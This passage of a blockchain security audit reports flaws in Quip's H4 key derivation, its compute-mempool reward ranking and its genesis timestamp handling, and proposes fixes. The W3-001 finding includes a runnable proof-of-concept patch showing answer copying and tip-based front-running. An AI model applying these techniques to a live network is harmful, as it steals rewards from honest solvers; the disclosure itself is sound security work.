| Scan | wp-2 (pqhybridsign integration), 2026-11-11 |
| Export file | `003-h4-keys-created-with-a-derivation-path-lose-their-post-quant.md` |

H4 keys created with a `//` derivation path lose their post-quantum protection

#### Summary

Quip's H4 keys are meant to stay safe even if a quantum computer breaks sr25519, because the FN-DSA half does not depend on it. For keys created with a hard derivation path such as `<mnemonic>//babe`, the child seed is computed from the parent's sr25519 secret alone. A quantum attacker who breaks the parent's public sr25519 key can rebuild the whole hybrid key, FN-DSA half included, and take over that account or validator key.

#### Description

An H4 key is expanded from one 32-byte master seed into an sr25519 half and an FN-DSA-512 half. Breaking sr25519 alone should therefore never reveal the FN-DSA half.

For a SURI with a hard junction, `SubstrateH4::derive_seed` produces the child master seed ([sr25519\_fndsa512.rs:60-67](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/sr25519_fndsa512.rs#L60-L67)). It does this with plain sr25519 hard derivation:

```rust
let sr25519_pair = sr25519::Pair::from_seed(&seed);
let (_derived_pair, derived_seed) = sr25519_pair.derive(path, Some(seed))?;
derived_seed.ok_or(DeriveError::SoftKeyInPath)
```

sr25519 hard derivation feeds the chain code and the parent's secret scalar into its hash ([sr25519.rs:199-201](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/sr25519.rs#L199-L201), [schnorrkel derive.rs:122-142](https://docs.rs/schnorrkel/0.11.5/src/schnorrkel/derive.rs.html#122-142)). That scalar is exactly the discrete log of the parent's sr25519 public key.

The child seed then becomes the entire hybrid key, both halves included ([signature.rs:556-565](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/quip/primitives/crypto/src/substrate/signature.rs#L556-L565)). An attacker who can take sr25519 discrete logs can therefore rebuild the full key from the parent's public key and the junction label.

For a mnemonic, the parent master seed is the same 32 bytes as that mnemonic's plain sr25519 key ([crypto.rs:873-889](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/crypto.rs#L873-L889)). So the parent public key is the mnemonic's ordinary sr25519 account, for example its Polkadot or Kusama address if the phrase is reused there.

Junction labels are short strings or numbers. Each guess can be checked offline against the on-chain H4 public key.

pqhybridsign already ships the right construction. `derive_hard_junction` derives the child from the full parent master seed with HKDF ([derive.rs:207-219](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/crates/pqhybridsign/src/derive.rs#L207-219)), but nothing in the chain calls it. The library's design document says a junction "derives a new master seed, and both components derive again from it" ([DESIGN.md:818-820](https://gitlab.com/quip.network/pqhybridsign/-/blob/f56054cd713a21bd2fbe095a94701b765e7a0be4/DESIGN.md#L818-820)).

H2 GRANDPA keys are not affected. ed25519 hard derivation hashes the parent seed, which a discrete log does not reveal ([ed25519.rs:66-69](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/primitives/core/src/ed25519.rs#L66-L69)).

Path-derived H4 keys are supported, but no documented procedure creates them. `insert-hybrid-key` advertises a "derivation path like `//Alice`" ([insert\_hybrid\_key.rs:46](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/node/src/insert_hybrid_key.rs#L46)), and `key insert --scheme hybrid-babe-h444` accepts the same SURIs.

The operator scripts and docs use a bare mnemonic, and the onboarding runbook generates session keys with `author_rotateKeysWithOwner`. The browser and Python signers reject any `/` in the phrase ([lib.rs:205-207](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/crates/transaction-crypto-core/src/lib.rs#L205-207)). Only operators who add a path by hand are exposed.

A rebuilt key gives full control of whatever it is used for. On the testnet preset each operator's account id is the hash of its BABE key, so one key covers both the funds and the validator role. Before spec 120 an operator key also held sudo; spec 120 removed the sudo pallet, so a rebuilt key no longer leads to Root.

A rebuilt BABE key can also be used to equivocate on the victim's behalf. With equivocation reports enabled, the victim is slashed by `(3k/n)^2` of its exposure ([equivocation.rs:93-96](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/babe/src/equivocation.rs#L93-L96)). That is 36% with five validators, deferred 27 eras ([slashing.rs:23](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/slashing.rs#L23)) and cancellable by the council.

#### Impact (Low)

For any H4 key created with a hard derivation path, the FN-DSA half gives no protection against a quantum attacker, who can take that key's funds or use its validator role. Likelihood is low because every documented key procedure and signer avoids derivation paths, and the attacker also needs the parent's sr25519 public key, which is only public if the victim reuses the same phrase on Polkadot or Kusama.

#### Mitigation

- Derive H4 junctions with pqhybridsign's own HKDF construction instead of sr25519 hard derivation, keeping soft junctions rejected:

```diff
     ) -> Result<[u8; MASTER_SEED_LEN], DeriveError> {
-        let sr25519_pair = sr25519::Pair::from_seed(&seed);
-        let (_derived_pair, derived_seed) = sr25519_pair.derive(path, Some(seed))?;
-        derived_seed.ok_or(DeriveError::SoftKeyInPath)
+        path.try_fold(seed, |parent, junction| match junction {
+            DeriveJunction::Hard(cc) => pqhybridsign::derive::derive_hard_junction(&parent, &cc)
+                .map_err(|_| DeriveError::SoftKeyInPath),
+            DeriveJunction::Soft(_) => Err(DeriveError::SoftKeyInPath),
+        })
     }
```

- This changes every path-derived H4 key, including the `//Alice` style dev presets and fixtures, so operators who used a path must rotate their keys after the upgrade.
- Until the fix ships, remove "derivation path like `//Alice`" from the `insert-hybrid-key` help text and document that H4 keys should be created from a bare mnemonic.

<a id="w3-001"></a>

### W3-001: Anyone can copy another solver's answer and take its compute mempool reward

| Field | Value |
|---|---|
| Severity | Critical |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `001-anyone-can-copy-another-solver-s-answer-and-take-its-compute.md` |

Anyone can copy another solver's answer and take its compute mempool reward

#### Summary

The compute mempool pays solvers by account rank, and it never checks whether an answer was already submitted by someone else. Solver answers are public both while pending and after they land, so anyone can resubmit an honest solver's exact answer from fresh accounts. The copies take most of a Top-N reward with no race at all, and with a slightly higher tip they take the whole reward under any payout mode, while the solver who did the work is paid nothing.

#### Description

A proposer locks a reward and posts an Ising problem. Solvers submit spin vectors, and lower energy ranks higher. At expiry the reward is paid by rank: winner-take-all under `SingleBest`, or split across the top `n` under `TopNEqual` and `TopNWeighted`.

Ranking entries record only an account and an energy ([types.rs:226-238](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/types.rs#L226-238)). Nothing ties a paid slot to the answer behind it, or to the account that found that answer.

The only duplicate check compares a submission with the same account's previous one ([lib.rs:1271-1277](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L1271-1277)). A fresh account has no previous submission, so it passes with any payload, including a byte-for-byte copy.

```rust
let previous = OrderSolutions::<T>::get(order_id, &solver);
ensure!(
    previous.as_ref().is_none_or(|accepted| best_energy < accepted.best_energy_milli),
    Error::<T>::SolutionNotImproved
);
```

New solver accounts are cheap. [`register_solver`](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L481-504) needs only a signed origin and takes no deposit.

A pending [`submit_solution`](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L602-608) is gossiped to every node and listed by [`author_pendingExtrinsics`](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/rpc/src/author/mod.rs#L191-L193). Once included, the accepted payload sits in public [`OrderSolutions`](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L297-305) storage.

A copy has exactly the same energy as the original, so the tie rule decides who is paid. Top-N ranking uses a stable sort by energy and then truncates to `n` ([rewards.rs:14-26](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/rewards.rs#L14-26)). Equal entries keep their arrival order, and the latest arrivals are the ones cut. `SingleBest` replaces its leader only on a strictly lower energy ([lib.rs:1602-1605](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L1602-1605)), so the first equal answer keeps the win.

Payout reads only this ranking ([lib.rs:1658-1681](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L1658-1681)). Settlement is permissionless, and the proposer cannot reclaim once any answer exists ([lib.rs:689](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L689)).

Arrival order inside a block can be bought. The pool serves higher priority first ([ready.rs:55-62](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/transaction-pool/src/graph/ready.rs#L55-L62)). Priority is `(tip + 1)` times a factor from the call's weight and length ([lib.rs:871-911](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/transaction-payment/src/lib.rs#L871-L911)). A copy is the same call as the original, so one planck more of tip puts it first.

The answer window closes `block_wait` blocks after the first accepted answer ([lifecycle.rs:6-26](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lifecycle.rs#L6-26)). With `block_wait = 0`, every later answer in that same block is rejected, so one front-running copy is the only answer accepted.

| Variant                         | Attacker needs                                                            | Honest solver is paid           | Attacker is paid                                  |
| ------------------------------- | ------------------------------------------------------------------------- | ------------------------------- | ------------------------------------------------- |
| Copy after inclusion, Top-N     | The answer from chain state and a window of 2+ blocks                     | 1/n                             | (n-1)/n, and weaker honest solvers are pushed out |
| Front-run                       | The pending answer, copied once per paid slot, with a tip 1 planck higher | 0                               | 100%                                              |
| Front-run with `block_wait = 0` | One copy                                                                  | 0, rejected with `OrderNotOpen` | 100%                                              |

Each copy costs about 0.088 QUIP in fees, because `submit_solution` is always charged at the configured maximum weight ([lib.rs:596-600](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-compute-mempool/src/lib.rs#L596-600)).

The separate PoW pallet blocks copying by giving each miner its own puzzle, derived from a nonce bound to the miner's account ([lib.rs:1086-1103](https://gitlab.com/quip.network/quip-validator/-/blob/84d407544eddcfa2a2ed1ab4b90c9994491cc95a/pallets/quantum-pow/src/lib.rs#L1086-1103)). The mempool can't do that, because every solver works on the same puzzle, and it has no other bulwark against copying.

The transaction pool and tip ordering are unmodified upstream code. The defect is the pallet's account-only ranking and its tie rule.

#### Impact (Critical)

Any account can take most or all of the reward on every `Open` or type-filtered compute order (any order not limited to a named list of solvers), every time, with no race needed, so no honest solver can safely submit and the compute market stops working. The loss per order is the full escrowed reward, which has no cap, at about 0.088 QUIP per copy.

#### Mitigation

- Use commit-reveal for answers. Solvers first commit `hash(order_id, account, answer, salt)`, reveal only after commits close, and a reveal counts only if it matches a commit from the same account. Break ties by commit order, not by transaction order.
- A cross-account duplicate check is not a substitute for commit-reveal, because equal-energy copies are easy to disguise. When every `h` is 0, the flipped vector `-s` has the same energy, reordering the submitted vectors changes the bytes, and flipping any spin whose local field `h_i + sum_j J_ij s_j` is 0 leaves the energy unchanged. Canonicalizing (sign-normalize each vector, sort the set) defeats the first two but not the third.
- Give every order a minimum answer window, so one early answer cannot close it inside its own block. Under commit-reveal, the commit phase should last at least one full block so the first commit cannot end it. Without commit-reveal, requiring `block_wait >= 1` is only partial hardening: it stops one early copy or junk answer from closing the order in its own block, but it does not stop copying.

#### Proof of Concept

Both PoCs ran at the audit commit [`84d40754`](https://gitlab.com/quip.network/quip-validator/-/commit/84d407544eddcfa2a2ed1ab4b90c9994491cc95a), which pins the polkadot-sdk fork at `d511a17`. The three pallet tests also pass unchanged on the latest `main`, [`28e2436e`](https://gitlab.com/quip.network/quip-validator/-/commit/28e2436e57f07057e56f25d62fb664d2714581d4).

- The pallet tests cover the three variants with the existing mock.
  - Copy after inclusion: three copies read from storage take 750 of a 1,000 Top-4 reward and push out a weaker honest solver.
  - Front-run: copies placed first take the whole reward under `SingleBest` and Top-2, while the honest answer is accepted but unpaid.
  - `block_wait = 0`: one copy takes a Top-32 order, and the honest answer is rejected.
- The runtime test uses real hybrid-signed transactions and the real fee configuration. It takes each transaction's pool priority from `Executive::validate_transaction` and applies them in that order. The copy with one planck more tip gets pool priority 44 against the victim's 22, and wins the whole 10 QUIP reward for a 0.088 QUIP fee.

Apply the patch below from the repository root at `84d40754` with `git apply poc.patch`, then run with `cargo test -p pallet-quantum-compute-mempool --lib poc_run6_01 -- --nocapture --test-threads=1` and `cargo test -p quip-protocol-runtime --lib poc_run6_01 -- --nocapture`.

The patch appends the three pallet tests to `pallets/quantum-compute-mempool/src/tests.rs` and adds the runtime test to the end of `mod tests` in `runtime/src/lib.rs`.

```diff
diff --git a/pallets/quantum-compute-mempool/src/tests.rs b/pallets/quantum-compute-mempool/src/tests.rs
index c29bdf9..a9e9fae 100644
--- a/pallets/quantum-compute-mempool/src/tests.rs
+++ b/pallets/quantum-compute-mempool/src/tests.rs
@@ -2865,3 +2865,206 @@ fn submission_wrapper_covers_every_full_measured_case_without_double_charging_db
     check::<crate::benchmark_weights::SubstrateWeight<Test>, crate::weights::SubstrateWeight<Test>>(
     );
 }
+
+// ---------------------------------------------------------------------------
+// PoC: any account can resubmit another solver's exact answer and
+// take the reward slot. `sample_params()` has h = 0 and J(0,1) = -1000, so
+// `sample_solution()` [1, 1] scores -1000 (best) and `alternate_solution()`
+// [1, -1] scores +1000 (weaker). Accounts 10, 11, 12 are attacker sybils:
+// freshly registered, never funded, never solved anything.
+// ---------------------------------------------------------------------------
+
+const POC_REWARD: u128 = 1_000;
+const POC_HONEST_BEST: u64 = 2;
+const POC_HONEST_WEAKER: u64 = 3;
+const POC_SETTLER: u64 = 4;
+
+fn poc_register(accounts: &[u64]) {
+    for who in accounts {
+        assert_ok!(QuantumComputeMempool::register_solver(
+            RuntimeOrigin::signed(*who),
+            MinerType::Cpu
+        ));
+    }
+}
+
+fn poc_propose(
+    spec_id: <Test as frame_system::Config>::Hash,
+    resolution: RewardResolution,
+    block_wait: u64,
+) -> u64 {
+    let order_id = NextOrderId::<Test>::get();
+    assert_ok!(QuantumComputeMempool::propose_job(
+        RuntimeOrigin::signed(1),
+        spec_id,
+        sample_params(),
+        POC_REWARD,
+        JobMode::Open,
+        resolution,
+        10,
+        block_wait,
+        ResultDelivery::OnChainOnly,
+    ));
+    order_id
+}
+
+fn poc_submit(
+    who: u64,
+    order_id: u64,
+    solutions: crate::SolutionsOf<Test>,
+) -> frame_support::dispatch::DispatchResultWithPostInfo {
+    use sp_runtime::traits::Dispatchable;
+    RuntimeCall::QuantumComputeMempool(crate::Call::submit_solution {
+        order_id,
+        solutions,
+    })
+    .dispatch(RuntimeOrigin::signed(who))
+}
+
+fn poc_ranked(order_id: u64) -> Vec<u64> {
+    crate::OrderTopSolvers::<Test>::get(order_id)
+        .iter()
+        .map(|entry| entry.solver)
+        .collect()
+}
+
+/// Reward received: genesis accounts 1..=4 start at 1_000_000, sybils at 0.
+fn poc_gain(who: u64) -> u128 {
+    let start = if (1..=4).contains(&who) { 1_000_000 } else { 0 };
+    Balances::free_balance(who) - start
+}
+
+fn poc_settle(order_id: u64) {
+    assert_eq!(
+        JobOrders::<Test>::get(order_id).unwrap().status,
+        OrderStatus::Expired
+    );
+    assert_ok!(QuantumComputeMempool::claim_reward(
+        RuntimeOrigin::signed(POC_SETTLER),
+        order_id
+    ));
+}
+
+/// Flavor 1: copy after the fact. No mempool access and no race: the winning
+/// answer is read from public `OrderSolutions` storage one block later and
+/// resubmitted from three sybils. They take 3/4 of a Top-4 reward, and the
+/// weaker honest solver is pushed out of the paid set.
+#[test]
+fn poc_run6_01_copy_after_top_n_takes_three_quarters() {
+    new_test_ext().execute_with(|| {
+        let attackers = [10, 11, 12];
+        poc_register(&[POC_HONEST_BEST, POC_HONEST_WEAKER]);
+        poc_register(&attackers);
+        let spec_id = register_spec();
+        let order = poc_propose(spec_id, RewardResolution::TopNEqual { n: 4 }, 3);
+
+        // Block 1: two honest solvers submit distinct work.
+        assert_ok!(poc_submit(POC_HONEST_BEST, order, sample_solution()));
+        assert_ok!(poc_submit(POC_HONEST_WEAKER, order, alternate_solution()));
+        assert_eq!(poc_ranked(order), vec![POC_HONEST_BEST, POC_HONEST_WEAKER]);
+
+        // Block 2: read the accepted answer from storage and resubmit it.
+        run_to_block(2);
+        let stolen = OrderSolutions::<Test>::get(order, POC_HONEST_BEST)
+            .unwrap()
+            .solutions;
+        for who in attackers {
+            assert_ok!(poc_submit(who, order, stolen.clone()));
+        }
+        assert_eq!(poc_ranked(order), vec![POC_HONEST_BEST, 10, 11, 12]);
+        assert_eq!(JobOrders::<Test>::get(order).unwrap().solution_count, 5);
+
+        // The window closes at block 1 + 3 and anyone settles.
+        run_to_block(4);
+        poc_settle(order);
+
+        let stolen_total: u128 = attackers.iter().map(|who| poc_gain(*who)).sum();
+        println!(
+            "[flavor 1: copy after, TopNEqual{{4}}, reward {POC_REWARD}] honest best = {}, \
+             honest weaker = {}, attacker sybils = {stolen_total}",
+            poc_gain(POC_HONEST_BEST),
+            poc_gain(POC_HONEST_WEAKER),
+        );
+        assert_eq!(poc_gain(POC_HONEST_BEST), 250);
+        assert_eq!(poc_gain(POC_HONEST_WEAKER), 0);
+        assert_eq!(stolen_total, 750);
+    });
+}
+
+/// Flavor 2: front-run. The honest answer is visible while pending; copies
+/// with a higher tip execute first in the same block (the tip-to-priority
+/// ordering is shown against the real runtime in a separate test). The
+/// honest submission is accepted but paid nothing: a tie never replaces the
+/// SingleBest leader, and in Top-N the latest equal entry is truncated.
+#[test]
+fn poc_run6_01_front_run_takes_the_whole_reward() {
+    new_test_ext().execute_with(|| {
+        poc_register(&[POC_HONEST_BEST, 10, 11]);
+        let spec_id = register_spec();
+        let single = poc_propose(spec_id, RewardResolution::SingleBest, 3);
+        let top_two = poc_propose(spec_id, RewardResolution::TopNEqual { n: 2 }, 3);
+
+        // Block 1, in pool priority order: attacker copies first, then the
+        // honest transaction they were copied from.
+        let pending = sample_solution();
+        assert_ok!(poc_submit(10, single, pending.clone()));
+        assert_ok!(poc_submit(POC_HONEST_BEST, single, pending.clone()));
+        assert_ok!(poc_submit(10, top_two, pending.clone()));
+        assert_ok!(poc_submit(11, top_two, pending.clone()));
+        assert_ok!(poc_submit(POC_HONEST_BEST, top_two, pending.clone()));
+
+        // The honest work is stored and counted, but holds no paid slot.
+        assert!(OrderSolutions::<Test>::contains_key(single, POC_HONEST_BEST));
+        assert!(OrderSolutions::<Test>::contains_key(top_two, POC_HONEST_BEST));
+        assert_eq!(OrderFrontRunner::<Test>::get(single).unwrap().solver, 10);
+        assert_eq!(poc_ranked(top_two), vec![10, 11]);
+
+        run_to_block(4);
+        poc_settle(single);
+        poc_settle(top_two);
+
+        println!(
+            "[flavor 2: front-run, SingleBest + TopNEqual{{2}}, reward {POC_REWARD} each] \
+             honest solver = {}, attacker 10 = {}, attacker 11 = {}",
+            poc_gain(POC_HONEST_BEST),
+            poc_gain(10),
+            poc_gain(11),
+        );
+        assert_eq!(poc_gain(POC_HONEST_BEST), 0);
+        assert_eq!(poc_gain(10), 1_500);
+        assert_eq!(poc_gain(11), 500);
+    });
+}
+
+/// Flavor 3: `block_wait = 0`. The first accepted submission closes the
+/// window for the rest of its own block, so one front-running copy takes a
+/// Top-32 order outright and the honest solver is rejected.
+#[test]
+fn poc_run6_01_zero_block_wait_one_copy_takes_top_32() {
+    new_test_ext().execute_with(|| {
+        poc_register(&[POC_HONEST_BEST, 10]);
+        let spec_id = register_spec();
+        let order = poc_propose(spec_id, RewardResolution::TopNEqual { n: 32 }, 0);
+
+        let pending = sample_solution();
+        assert_ok!(poc_submit(10, order, pending.clone()));
+        assert_eq!(
+            poc_submit(POC_HONEST_BEST, order, pending).unwrap_err().error,
+            crate::Error::<Test>::OrderNotOpen.into()
+        );
+        assert!(!OrderSolutions::<Test>::contains_key(order, POC_HONEST_BEST));
+        assert_eq!(poc_ranked(order), vec![10]);
+
+        run_to_block(2);
+        poc_settle(order);
+
+        println!(
+            "[flavor 3: block_wait 0, TopNEqual{{32}}, reward {POC_REWARD}] \
+             honest solver = {} (rejected: OrderNotOpen), attacker = {}",
+            poc_gain(POC_HONEST_BEST),
+            poc_gain(10),
+        );
+        assert_eq!(poc_gain(POC_HONEST_BEST), 0);
+        assert_eq!(poc_gain(10), POC_REWARD);
+    });
+}
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index da8128c..41022e1 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1642,6 +1642,135 @@ mod tests {
             );
         });
     }
+
+    /// PoC run6-01-H, front-run in the real runtime. A victim's pending
+    /// `submit_solution` and the attacker's byte-identical copy with a tip one
+    /// planck higher are validated exactly as the node's transaction pool does
+    /// (`Executive::validate_transaction`). The pool's ready queue serves
+    /// higher priority first, so the block applies the copy first, and the
+    /// attacker is paid the whole SingleBest reward.
+    #[test]
+    fn poc_run6_01_tip_one_planck_higher_front_runs_a_pending_solution() {
+        use frame_support::{
+            assert_ok,
+            traits::{Currency, Hooks},
+        };
+        use pallet_quantum_compute_mempool::{
+            types::{IsingParams, JobMode, MinerType, ResultDelivery, RewardResolution},
+            OrderFrontRunner, OrderSolutions,
+        };
+        use sp_runtime::transaction_validity::TransactionSource;
+
+        fn signed_with_tip(sender: &HybridPair, call: RuntimeCall, tip: Balance) -> UncheckedExtrinsic {
+            let tx_ext = native_tx_extension(generic::Era::Immortal, 0, tip);
+            let payload = SignedPayload::new(call.clone(), tx_ext.clone()).unwrap();
+            let signature = payload.using_encoded(|encoded| HybridTxSignature::sign(sender, encoded));
+            let address = Address::Id(account_id_from_public(&sender.public()));
+            generic::UncheckedExtrinsic::new_signed(call, address, signature, tx_ext).into()
+        }
+
+        fn pool_priority(xt: UncheckedExtrinsic) -> u64 {
+            frame_support::storage::with_transaction(|| {
+                let validity = Executive::validate_transaction(
+                    TransactionSource::External,
+                    xt,
+                    System::parent_hash(),
+                );
+                sp_runtime::TransactionOutcome::Rollback(Ok::<_, sp_runtime::DispatchError>(validity))
+            })
+            .unwrap()
+            .expect("valid transaction")
+            .priority
+        }
+
+        let mut genesis = RuntimeGenesisConfig::default();
+        genesis.quantum_compute_mempool.default_ising_spec_builder = Some(AccountId::new([1; 32]));
+        let mut ext = sp_io::TestExternalities::new(genesis.build_storage().unwrap());
+        ext.execute_with(|| {
+            System::set_block_number(1);
+            let proposer = AccountId::new([7; 32]);
+            let victim = HybridPair::from_string("//Alice", None).unwrap();
+            let attacker = HybridPair::from_string("//Bob", None).unwrap();
+            let victim_id = account_id_from_public(&victim.public());
+            let attacker_id = account_id_from_public(&attacker.public());
+            for who in [&proposer, &victim_id, &attacker_id] {
+                <Balances as Currency<AccountId>>::make_free_balance_be(who, 100 * UNIT);
+            }
+            for who in [&victim_id, &attacker_id] {
+                assert_ok!(QuantumComputeMempool::register_solver(
+                    RuntimeOrigin::signed(who.clone()),
+                    MinerType::Cpu
+                ));
+            }
+            let reward = 10 * UNIT;
+            assert_ok!(QuantumComputeMempool::propose_job(
+                RuntimeOrigin::signed(proposer.clone()),
+                QuantumComputeMempool::default_ising_spec_id(),
+                IsingParams {
+                    nodes: vec![0, 1].try_into().unwrap(),
+                    edges: vec![(0, 1)].try_into().unwrap(),
+                    h_values: vec![0, 0].try_into().unwrap(),
+                    j_values: vec![-1000].try_into().unwrap(),
+                    max_energy_milli: None,
+                    min_diversity_milli: None,
+                    min_solutions: None,
+                },
+                reward,
+                JobMode::Open,
+                RewardResolution::SingleBest,
+                10,
+                5,
+                ResultDelivery::OnChainOnly,
+            ));
+
+            // The victim's pending call, and the attacker's byte-identical copy.
+            let call: RuntimeCall = pallet_quantum_compute_mempool::Call::submit_solution {
+                order_id: 0,
+                solutions: vec![vec![1i8, 1].try_into().unwrap()].try_into().unwrap(),
+            }
+            .into();
+            let victim_tip: Balance = 0;
+            let victim_xt = signed_with_tip(&victim, call.clone(), victim_tip);
+            let attacker_xt = signed_with_tip(&attacker, call, victim_tip + 1);
+
+            let victim_priority = pool_priority(victim_xt.clone());
+            let attacker_priority = pool_priority(attacker_xt.clone());
+            assert!(attacker_priority > victim_priority);
+
+            // Ready queue order: higher priority first (sc-transaction-pool
+            // graph/ready.rs `TransactionRef::cmp`). Apply in that order.
+            let mut block = vec![(victim_priority, victim_xt), (attacker_priority, attacker_xt)];
+            block.sort_by(|a, b| b.0.cmp(&a.0));
+            for (_, xt) in block {
+                assert_ok!(Executive::apply_extrinsic(xt).unwrap());
+            }
+            assert_eq!(OrderFrontRunner::<Runtime>::get(0).unwrap().solver, attacker_id);
+            assert!(OrderSolutions::<Runtime>::contains_key(0, &victim_id));
+
+            let victim_before = Balances::free_balance(&victim_id);
+            let attacker_before = Balances::free_balance(&attacker_id);
+            let attacker_fee = 100 * UNIT - attacker_before;
+
+            // first_solution_at = 1, block_wait = 5: finalised at block 6.
+            System::set_block_number(6);
+            QuantumComputeMempool::on_initialize(6);
+            assert_ok!(QuantumComputeMempool::claim_reward(
+                RuntimeOrigin::signed(proposer.clone()),
+                0
+            ));
+
+            let victim_gain = Balances::free_balance(&victim_id) - victim_before;
+            let attacker_gain = Balances::free_balance(&attacker_id) - attacker_before;
+            println!(
+                "[runtime front-run] priority victim (tip {victim_tip}) = {victim_priority}, \
+                 attacker (tip {}) = {attacker_priority}; attacker fee = {attacker_fee} planck; \
+                 reward = {reward}: victim paid {victim_gain}, attacker paid {attacker_gain}",
+                victim_tip + 1,
+            );
+            assert_eq!(victim_gain, 0);
+            assert_eq!(attacker_gain, reward);
+        });
+    }
 }
 
 // Create the runtime by composing the FRAME pallets that were previously configured.
```

<a id="w3-002"></a>

### W3-002: A genesis validator can backdate block 1 to 1970 and make a new chain mint 57 years of QUIP at launch

| Field | Value |
|---|---|
| Severity | Critical |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `002-a-genesis-validator-can-backdate-block-1-to-1970-and-make-a.md` |

A genesis validator can backdate block 1 to 1970 and make a new chain mint 57 years of QUIP at launch

#### Summary

A new Quip chain starts both of its time-based reward schedules from the timestamp of its very first block, and nothing stops that timestamp from being in 1970. A single genesis validator that launches its node with the clock set back makes the chain mint about 1.71 billion QUIP into the reward pots within seconds, and makes the first staking era pay about 570 million QUIP to validators, against a budget of 40 million QUIP per year.

#### Description

The emission controller mints 30 million QUIP a year into the Ising and QVRF pots. Each block it computes the amount owed as the time since its start anchor multiplied by the annual rate.

When genesis sets no start time, [`accrue`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/emission-controller/src/lib.rs#L394-401) stores the first non-zero block timestamp it sees as the anchor:

```rust
pub fn accrue(now: u64) {
    if !Enabled::<T>::get() || now == 0 {
        return;
    }
    let Some(start) = StartAt::<T>::get() else {
        StartAt::<T>::put(now); // any non-zero timestamp, including 1970, becomes the anchor
        return;
    };
```

Every genesis preset, mainnet included, ships [`start_at: None`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/genesis_config_presets.rs#L328). The only check rejects a start of exactly zero ([lib.rs:183-186](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/emission-controller/src/lib.rs#L183-186)), even though the storage comment promises the anchor is "never Unix epoch" ([lib.rs:137](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/emission-controller/src/lib.rs#L137)).

Staking has the same anchor. `pallet_staking` sets era 0's start to block 1's timestamp ([mod.rs:972-974](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/staking/src/pallet/mod.rs#L972-974)). Quip's [`FixedStakingPayout`](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/runtime/src/configs/staking_rewards.rs#L27-37) pays 10 million QUIP a year in proportion to the era's length, with no cap.

Nothing bounds block 1's timestamp from below. `pallet_timestamp` skips its minimum-step check when the previous timestamp is zero ([lib.rs:264](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/timestamp/src/lib.rs#L264)). Its inherent check only rejects timestamps in the future or below 3,000 ms ([lib.rs:318-322](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/timestamp/src/lib.rs#L318-322)).

